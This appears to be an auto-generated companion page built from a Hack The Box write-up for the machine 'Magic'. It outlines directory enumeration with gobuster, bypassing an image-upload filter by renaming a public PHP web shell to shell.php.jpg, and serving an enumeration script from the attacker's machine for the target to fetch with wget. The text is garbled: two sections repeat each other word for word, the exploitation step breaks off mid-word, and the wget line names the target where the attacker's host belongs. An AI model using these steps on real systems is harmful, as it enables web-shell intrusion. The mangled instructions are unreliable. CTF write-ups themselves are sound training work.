# Write Up Magic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-50768CC30DA80DC1`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Magic/IceL0rd-Magic.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Magic/IceL0rd-Magic.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

http://{target_ip}/ After this I ran gobuster, in order to enumerate the web page for files and directories. gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3- medium.txt -x php,txt.html We see some interesting pages: upload.php login.php The login page.

## Concept

http://{target_ip}/ After this I ran gobuster, in order to enumerate the web page for files and directories. gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3- medium.txt -x php,txt.html We see some interesting pages: upload.php login.php The login page.

## Objective

Reproduce the documented solution for Write Up Magic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Post-Exploitation

## Tools

nmap, gobuster, wget, python, file

## Phases

### exploitation: Exploitation

I tried simple uploading bypass to add .jpg at the end of the file. When I try to upload the image, I get the following banner. After some trying some stuff, I found the following recourse: https://github.com/jgor/php-jpeg-shell/blob/master/shell.php I download it to my system. If we can upload this, then we have an LFI. First, we need to add .jpg extension at the end. mv shell.php shell.php.jpg We upload the image. Uploaded it successfully. Now we need to find where the file is uploaded. gobust

### exploitation: Post-Exploitation

Running enumeration script: lse.sh Kali System: python3 -m http.server 80 Target System: wget http://{target_ip}/lse.sh In order to run the script. bash lse.sh We see an unusual binary. /bin/sysinfo

**Expected:** We see an unusual binary.

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Magic/IceL0rd-Magic.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Magic/IceL0rd-Magic.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
